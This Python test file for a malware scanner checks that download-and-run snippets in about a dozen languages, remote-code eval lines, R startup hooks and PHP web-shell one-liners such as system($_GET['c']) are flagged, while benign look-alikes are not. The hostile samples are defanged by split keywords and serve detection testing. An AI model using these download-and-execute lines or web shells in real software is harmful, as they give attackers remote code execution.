# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""R, Julia, Ruby, Perl, PHP, Groovy, Dart, Nim, Scala and MATLAB: text that fetches a program and starts it, or runs what it fetched (srcfetch.py), and
PHP pages that run what a visitor sends. The samples are fragments, their telling words are split up here, and nothing is run."""
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import srcfetch as C


def P(s):
    return s.replace('~~', '')


BARE, OPEN = 'http://203.0.113.9/a', 'https://files.maker.example.app/a'
# name, text with %s for the address
SAVED = {
 'r': ('x.R', "download.file('%s','a.exe',mode='wb');shell.ex~~ec('a.exe')"),
 'julia': ('x.jl', 'download("%s","a.exe");run(`a.exe`)'),
 'ruby': ('x.rb', "require 'open-uri'\nFile.binwrite('a.exe',URI.open('%s').read)\nsys~~tem('a.exe')"),
 'ruby plain': ('x.rb', "require 'open-uri'\nFile.binwrite('a.exe',URI.open('%s').read)\nsys~~tem 'a.exe'"),
 'perl': ('x.pl', "use LWP::Simple;\nmy $f='a.exe';\ngetstore('%s',$f);\nsys~~tem($f);"),
 'php': ('x.php', "<?php file_put_contents('a.exe',file_get_contents('%s'));ex~~ec('a.exe');"),
 'groovy': ('x.groovy', "new File('a.exe').bytes=new URL('%s').bytes\n'a.exe'.ex~~ecute()"),
 'dart': ('x.dart', "final r=await http.get(Uri.parse('%s'));File('a.exe').writeAsBytesSync(r.bodyBytes);Pro~~cess.run('a.exe',[]);"),
 'nim': ('x.nim', 'writeFile("a.exe",newHttpClient().getContent("%s"))\ndiscard ex~~ecCmd("a.exe")'),
 'scala': ('x.scala', 'new URL("%s") #> new File("a.exe") !!\n"a.exe".!'),
 'matlab': ('x.m', "websave('a.exe','%s');\nsys~~tem('a.exe');"),
 'visual basic': ('x.vb', 'c.Down~~loadFile("%s","a.exe")\nPro~~cess.Start("a.exe")')}
INSIDE = {
 'r': ('x.R', "sou~~rce('%s')"),
 'r parse': ('x.R', "t<-readLines('%s')\nev~~al(pa~~rse(text=t))"),
 'julia': ('x.jl', 'include_~~string(Main,String(HTTP.get("%s").body))'),
 'groovy': ('x.groovy', "ev~~aluate(new URL('%s').text)"),
 'gradle': ('build.gradle', "('cmd /c '+new URL('%s').text).ex~~ecute()"),
 'matlab': ('x.m', "ev~~al(webread('%s'))")}


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class MoreLanguages(unittest.TestCase):
    def test_saved_and_started(self):
        for k, (name, text) in SAVED.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(name, text % BARE)[0], 45)
                self.assertLess(rate(name, text % OPEN)[0], 45)             # (what an updater does as well)
                self.assertLess(rate(name, (text % BARE).replace("'a.exe'.ex", "'b.exe'.ex").replace('"a.exe".!', '"b.exe".!').replace('Cmd("a.', 'Cmd("b.')
                                     .replace("run('a.", "run('b.").replace('run(`a.', 'run(`b.').replace("tem('a.", "tem('b.").replace("tem 'a.", "tem 'b.")
                                     .replace("ec('a.", "ec('b.").replace('tem($f', 'tem($g').replace('Start("a.', 'Start("b.'))[0], 20)

    def test_run_inside(self):
        for k, (name, text) in INSIDE.items():
            with self.subTest(k):
                self.assertGreaterEqual(rate(name, text % BARE)[0], 45)

    def test_when_r_starts(self):
        for name, text in (('.Rprofile', SAVED['r'][1] % OPEN), ('zzz.R', '.onLoad <- function(a, b) {\n  ' + SAVED['r'][1] % OPEN + '\n}')):
            with self.subTest(name):
                score, why = rate(name, text)
                self.assertGreaterEqual(score, 45)
                self.assertIn(C.BY_ITSELF, why)

    def test_a_page_that_runs_what_a_visitor_sends(self):
        for text in ("sys~~tem($_G~~ET['c']);", "@ev~~al($_PO~~ST['a']);", "ev~~al(base64_~~decode($_PO~~ST['a']));", "$c = $_REQ~~UEST['c'];\necho shell_ex~~ec($c);", "$_G~~ET['a']($_PO~~ST['b']);",
                     "echo `$_G~~ET[c]`;", "if(isset($_G~~ET['c'])){ passthru(trim($_G~~ET['c'])); }"):
            with self.subTest(text):
                score, why = rate('x.php', '<?php ' + text)
                self.assertGreaterEqual(score, 45)
                self.assertIn(C.PAGE, why)
        for text in ("$a = $_G~~ET['a']; echo htmlspecialchars($a);", "ex~~ec('ping '.escapeshellarg($_G~~ET['ip']));", "$c = 'dir'; sys~~tem($c); $n = $_G~~ET['n'];", "$st->ex~~ecute($_PO~~ST);",
                     "// sys~~tem($_G~~ET['c']);", "ex~~ec('convert a.png b.png'); $x = $_PO~~ST['x'];", "$pdo->ex~~ec($_PO~~ST['q']);"):
            with self.subTest(text):
                self.assertEqual(rate('x.php', '<?php ' + text)[0], 0)

    def test_on_a_command_line(self):
        for k in ('php', 'ruby', 'perl', 'r', 'julia'):
            with self.subTest(k):
                r = E.new_result('')
                name, text = SAVED[k]
                E.rate_given(r, E.ext_of(name), P(text % BARE).replace('<?php ', '').replace('\n', ' ' if k == 'perl' else ';'))
                self.assertIn(50, [x[0] for x in r['reasons']])

    def test_r_and_julia_are_known_as_programs_that_run_scripts(self):
        import syscheck as S
        for cmd, want in (('Rscript.exe --vanilla -e "x <- 1"', [('r', 'x <- 1')]), ('"C:\\Program Files\\R\\bin\\Rscript.exe" -e "x"', [('r', 'x')]), ('julia.exe --eval "f()"', [('jl', 'f()')]),
                          ('julia.exe -t 4 -L a.jl -E "f()"', [('jl', 'f()')]), ('Rscript.exe a.R -e x', []),
                          ('ruby.exe -e "p 1"', [('rb', 'p 1')]), ('perl.exe -we "print 1"', [('pl', 'print 1')]), ('php.exe -r "echo 1;"', [('php', 'echo 1;')]), ('lua.exe -e "x()"', [('lua', 'x()')]), ('julia.exe a.jl', [])):
            with self.subTest(cmd):
                self.assertEqual(S.code_on_line(cmd), want)
        self.assertTrue(S.runs_files('Rscript.exe') and S.runs_files('julia.exe'))
        self.assertFalse(S.runs_files('rstudio.exe'))
        cmd = P('Rscript.exe -e "' + SAVED['r'][1] % BARE + '"')
        p = {'pid': 5, 'ppid': 1, 'name': 'Rscript.exe', 'path': 'C:\\Program Files\\R\\bin\\Rscript.exe', 'cmd': cmd}
        self.assertIn('high', [x['level'] for x in S.check_process(p, {5: p})])
        p = dict(p, cmd='Rscript.exe -e "rmarkdown::render(\'a.Rmd\')"')
        self.assertEqual(S.check_process(p, {5: p}), [])

    def test_ordinary_text_gets_nothing(self):
        for name, text in (('x.R', "sou~~rce('helpers.R')\nx <- read.csv(url('https://data.example.org/a.csv'))\nsys~~tem('ls')"),
                           ('x.R', "sou~~rce('https://bio.example.org/lite.R')"),
                           ('x.R', "download.file('https://data.example.org/a.zip','a.zip');unzip('a.zip')"),
                           ('x.jl', 'using Pkg\nPkg.add("HTTP")\ninclude("a.jl")\nrun(`git status`)'),
                           ('x.rb', "require 'open-uri'\nputs URI.open('https://example.org/a.json').read\nsys~~tem('bundle install')"),
                           ('build.gradle', "apply from: 'https://example.org/a.gradle'\ndef v = 'git describe'.ex~~ecute().text.trim()"),
                           ('x.php', "<?php $d=json_decode(file_get_contents('https://api.example.org/a'));echo $d->x;"),
                           ('x.m', "@implementation A\n- (void)b { [self c]; }\n@end")):
            with self.subTest(text[:50]):
                self.assertLess(rate(name, text)[0], 20)

    def test_hostile_files_do_not_take_long(self):
        for ext, x in (('php', "$a=$_G~~ET['c'];sys~~tem($b"), ('groovy', "new URL('http://203.0.113.9/a').ex~~ecute("), ('rb', "URI.open(a\nsys~~tem 'a.exe'\nFile.write("), ('scala', '"a"!"b"! new URL(')):
            with self.subTest(ext):
                start = time.perf_counter()
                C.signs(ext, P(x) * (1_000_000 // len(x)))
                self.assertLess(time.perf_counter() - start, 5)


if __name__ == '__main__':
    unittest.main()
